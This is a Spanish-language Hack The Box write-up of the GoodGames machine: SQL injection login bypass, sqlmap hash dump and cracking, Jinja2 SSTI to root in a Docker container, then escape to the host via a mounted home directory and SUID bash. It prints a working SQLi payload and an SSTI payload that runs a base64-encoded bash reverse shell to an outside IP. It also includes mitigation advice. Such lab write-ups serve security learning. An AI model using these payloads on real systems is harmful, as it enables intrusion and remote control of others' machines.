---
titulo: "GoodGames"
fecha: 2026-12-18
plataforma: htb
so: linux
dificultad: Fácil
estado: publicado
tecnicas: [enumeracion-web, fuzzing, inyeccion-sql, crackeo-de-hash, reutilizacion-de-credenciales, ssti, rce, escape-de-contenedor]
herramientas: [nmap, feroxbuster, burpsuite, sqlmap, nc, ssh]
htb: "https://app.hackthebox.com/machines/GoodGames"
---

# GoodGames

[![Icono de la máquina GoodGames en Hack The Box](capturas/goodgames-icono.png){ .maquina-icono }](https://app.hackthebox.com/machines/GoodGames)

## Resumen

Máquina **Linux** centrada en vulnerabilidades web. La tienda `goodgames.htb` (una app
**Flask**) tiene el login afectado por una **inyección SQL** que sirve para dos cosas: saltarse
la autenticación y entrar como **admin**, y volcar con **sqlmap** el hash de la contraseña del
administrador, que se **crackea** (`superadministrator`).

Como admin aparece un segundo panel, `internal-administration.goodgames.htb` (un **Flask Volt**
Dashboard) donde esas mismas credenciales entran. Su página de ajustes es vulnerable a **SSTI**
(plantillas Jinja2): a través del campo *Full Name* se logra **ejecución de comandos** y una
*reverse shell* como **root**… pero dentro de un **contenedor Docker**.

El contenedor tiene montado `/home/augustus` del **host real**. Como ahí se es root, se prepara
el acceso del usuario `augustus` (una bash con SUID en su directorio), se entra por **SSH al host**
desde la red del Docker y se ejecuta esa bash para obtener **root** en la máquina.

## Reconocimiento

TTL cercano a **63** → **Linux**:

![Ping y TTL 63](capturas/goodgames-01-ping.png)

Solo hay una web abierta, el puerto **80**, servido por **Werkzeug httpd 2.0.2 (Python 3.9.2)** —es
decir, una aplicación **Flask**— con el título *GoodGames | Community and Store*:

![Nmap: solo el puerto 80](capturas/goodgames-02-nmap-puertos.png)

La web es una tienda/comunidad de videojuegos:

![Web principal de GoodGames](capturas/goodgames-03-web.png)

Analizando las peticiones de la web, el dominio se llama **`goodgames.htb`** (aparece en el pie de
página); se añade al `/etc/hosts`:

![El pie de página revela goodgames.htb](capturas/goodgames-04-footer-dominio.png)

## Enumeración

Fuzzeando el dominio aparecen rutas interesantes: `blog`, `forgot-password`, `login`, `logout`,
`profile`, `server-status` y `signup`:

![Fuzzing de rutas](capturas/goodgames-05-feroxbuster.png)

La web permite **registrar una cuenta**, y una vez dentro hay un perfil de usuario:

![Perfil de usuario tras registrarse](capturas/goodgames-06-perfil-test.png)

Acceder directamente a `/login` devuelve un **405** porque la ruta solo acepta **POST**. Por eso el
siguiente paso es investigar los **formularios** (lo único donde se puede editar la entrada y
estudiar las respuestas del servidor):

![Formulario de registro / login](capturas/goodgames-07-signup.png)

## Acceso inicial — inyección SQL en el login

Se captura con **Burp** la petición `POST /login` normal:

![Petición de login normal en Burp](capturas/goodgames-08-login-burp.png)

Tras darle muchas vueltas: aunque la comilla devolvía un **200**, el **tamaño** de la respuesta
cambiaba. Introduciendo una **condición booleana** en el campo `email`, el servidor inicia sesión y
muestra el usuario de la web. Además, por el funcionamiento de la consulta, **la contraseña deja de
ser relevante**: se consigue entrar como administrador sin conocerla:

![Inyección SQL: login como administrador](capturas/goodgames-09-sqli-login.png)

El *payload* que permite loguearse como administrador en el formulario es:

```
' or 1=1-- -
```

## Volcado de la base de datos con sqlmap

El mismo parámetro `email` es inyectable para **extraer datos**. Con **sqlmap** (la SQLi es lenta,
lleva su tiempo) se enumeran las bases de datos —`information_schema` y `main`—:

![sqlmap: bases de datos](capturas/goodgames-10-sqlmap-bases-datos.png)

Las tablas de `main` son `user`, `blog` y `blog_comments`:

![sqlmap: tablas](capturas/goodgames-11-sqlmap-tablas.png)

La tabla `user` tiene las columnas `name`, `email`, `id` y `password`:

![sqlmap: columnas de user](capturas/goodgames-12-sqlmap-columnas.png)

Y se vuelca el **hash** de la contraseña del administrador (`2b22337f218b2d82dfc3b6f77e7cb8ec`):

![Hash del administrador](capturas/goodgames-13-hash-admin.png)

Es un **MD5** y se crackea a **`superadministrator`**:

![Hash crackeado: superadministrator](capturas/goodgames-14-hash-crackeado.png)

## Pivote al panel interno — `internal-administration.goodgames.htb`

Ya como administrador, la rueda de **configuración** (arriba a la izquierda) revela un segundo
dominio, **`internal-administration.goodgames.htb`**, un **Flask Volt Dashboard**:

![Login del panel interno (Flask Volt)](capturas/goodgames-15-internal-login.png)

Sus cabeceras confirman otra instancia de **Werkzeug 2.0.2** pero con **Python 3.6.7**:

![Versión del panel interno](capturas/goodgames-16-internal-version.png)

Las credenciales `admin` / `superadministrator` entran al panel:

![Dashboard del panel interno](capturas/goodgames-17-volt-dashboard.png)

## SSTI → RCE como root (en contenedor)

En **Settings** hay un formulario (*Full Name*) que **refleja lo que se escribe**. Eso huele a
**SSTI**, así que se prueba con un *polyglot* de caracteres de plantilla:

![Prueba de SSTI con caracteres de plantilla](capturas/goodgames-18-ssti-polyglot.png)

`{{7*7}}` devuelve **49**: hay inyección de plantillas y el motor es **Python/Jinja2**:

![{{7*7}} devuelve 49](capturas/goodgames-19-ssti-7x7.png)

Ejecutando `id` por SSTI, el proceso corre como **root** (`uid=0`):

![SSTI ejecutando id: uid=0(root)](capturas/goodgames-20-ssti-id-root.png)

Con el siguiente *payload* se consigue la *reverse shell*:

```
{{cycler.__init__.__globals__.os.popen('echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNS4yMzEvNDQ0NCAwPiYx|base64 -d|bash').read()}}
```

(el base64 es `bash -i >& /dev/tcp/10.10.15.231/4444 0>&1`.)

![Payload de reverse shell por SSTI](capturas/goodgames-21-ssti-rce-payload.png)

La shell llega como **root**, pero se está dentro de un **contenedor Docker** (directorio
`/backend` con `Dockerfile`):

![Shell de root dentro del contenedor](capturas/goodgames-22-shell-contenedor.png)

## Escapar del contenedor → flag de usuario

Enumerando el contenedor:

![Enumeración dentro del contenedor](capturas/goodgames-23-enum-contenedor.png)

`df -h` muestra algo clave: `/dev/sda1` está montado en **`/home/augustus`**, es decir, el
**directorio del usuario del host real** está montado dentro del contenedor:

![df -h: /home/augustus montado en el contenedor](capturas/goodgames-24-montaje-home.png)

Ahí está la **flag de usuario**, legible desde el contenedor:

![Flag de usuario en /home/augustus](capturas/goodgames-25-user-flag.png)

Con `ip route` se identifica el **host original** en la red del Docker: el contenedor es
`172.19.0.2` y la puerta de enlace (el host) es **`172.19.0.1`**:

![Red del Docker: host 172.19.0.1](capturas/goodgames-26-red-contenedor.png)

## Escalada a root en el host

Como dentro del contenedor se es **root** y `/home/augustus` está montado con permiso de escritura,
se prepara el acceso de `augustus`: se le deja una copia de `bash` con **SUID** (`.rootbash`) en su
directorio. El SSH no está abierto hacia fuera, pero **sí desde la propia red del Docker**, así que
se entra al host como `augustus` por SSH a `172.19.0.1`:

![SSH al host desde el contenedor](capturas/goodgames-27-ssh-host.png)

Ya como `augustus`, al ejecutar la bash SUID con `-p` se conserva el **euid=0(root)**:

![.rootbash -p → euid=0(root)](capturas/goodgames-28-rootbash.png)

Y se lee la **flag de root**:

![Flag de root](capturas/goodgames-29-root-flag.png)

![Máquina GoodGames resuelta](capturas/goodgames-30-solved.png)

## Mitigación

- **Inyección SQL (login y volcado):** usar **consultas parametrizadas**. Que una comilla cambie el
  tamaño de la respuesta ya delataba la inyección; nunca construir el SQL concatenando la entrada.
- **Contraseñas con MD5:** `superadministrator` cayó al instante porque el hash era **MD5 sin sal**.
  Guardar contraseñas con **bcrypt/argon2** y sal única.
- **Reutilización de credenciales:** la misma contraseña abría la web, el panel interno y el SSH.
  Credenciales distintas por servicio y, a ser posible, 2FA en el panel de administración.
- **SSTI:** no renderizar entrada del usuario como plantilla. Escapar siempre y separar datos de
  plantilla; el motor no debería interpretar `{{...}}` que venga de un formulario.
- **Docker:** no montar el *home* del host en un contenedor expuesto, y menos con el proceso web
  como **root**. Un contenedor comprometido no debería poder escribir en ficheros del host ni
  alcanzar su SSH. Principio de mínimo privilegio y segmentación de red.

## Lo que me costó / Lo que aprendí

GoodGames fue muy completa para ser fácil. Lo que más me costó fue el principio: la comilla me daba
**200** igual, y solo me di cuenta de la inyección al fijarme en que **cambiaba el tamaño** de la
respuesta. Ahí aprendí a no mirar solo el código de estado. Me gustó descubrir que la **misma SQLi**
servía para dos cosas distintas: saltarme el login y, retrocediendo, **volcar el hash** con sqlmap.

La parte de **SSTI** me enganchó: probar `{{7*7}}`, ver el `49` y entender que detrás había un
intérprete de Python entero al que podía pedirle `os.popen`. Y el final me enseñó lo que es un
**escape de contenedor**: tener root no servía de nada encerrado en el Docker, pero el **montaje de
`/home/augustus`** era el puente al host. Juntar "soy root en el contenedor" + "su home está
montado" + "el SSH está abierto por dentro" fue el clic que más me gustó de toda la máquina.
